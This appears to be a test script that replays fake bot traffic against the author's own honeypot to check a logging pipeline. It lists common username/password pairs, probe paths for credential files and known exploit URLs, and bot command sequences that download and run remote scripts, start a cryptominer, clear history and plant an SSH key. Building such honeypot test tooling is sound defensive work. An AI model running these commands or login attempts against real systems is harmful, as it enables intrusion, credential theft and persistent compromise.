# fake attack traffic, to test the whole pipeline (honeypot -> alloy -> loki -> grafana)
# before putting the box on the internet. replays the kind of sessions real bots run.
#
#   python tools/simulate.py honeypot 2222 8080 [rounds]
import asyncio
import random
import sys

import asyncssh

USERS = ["root", "admin", "ubuntu", "test", "oracle", "pi", "user", "postgres", "git", "deploy"]
PASSWORDS = ["123456", "password", "admin", "root", "12345678", "qwerty", "1q2w3e4r", "P@ssw0rd",
             "toor", "raspberry", "admin123", "letmein", "changeme", "abc123", "111111", "welcome"]

SCRIPTS = {
    "recon": ["uname -a", "nproc", "cat /proc/cpuinfo", "free -m", "whoami"],
    "dropper": ["cd /tmp", "wget http://198.51.100.23/bins/x86.sh", "chmod +x x86.sh", "sh x86.sh", "rm -rf x86.sh"],
    "dropper2": ["cd /tmp || cd /var/run", "curl -s http://203.0.113.77/i.sh | sh", "history -c"],
    "miner": ["nproc", "cd /tmp", "wget http://198.51.100.9/xmrig.tar.gz", "./xmrig -o stratum+tcp://pool.example:3333 -B"],
    "persistence": ["mkdir -p ~/.ssh", "echo ssh-rsa AAAAB3NzaC1yc2E... >> ~/.ssh/authorized_keys", "chattr +i ~/.ssh/authorized_keys"],
}

PATHS = ["/wp-login.php", "/xmlrpc.php", "/.env", "/.git/config", "/phpmyadmin/", "/admin", "/",
         "/cgi-bin/../../../../bin/sh", "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", "/.aws/credentials"]


async def ssh_try(host, port, user, pw, cmds=None):
    try:
        async with asyncssh.connect(host, port=port, username=user, password=pw, known_hosts=None,
                                    login_timeout=10, client_keys=None) as conn:
            for c in cmds or []:
                await conn.run(c, check=False)
            return True
    except (asyncssh.PermissionDenied, asyncssh.DisconnectError, OSError):
        return False


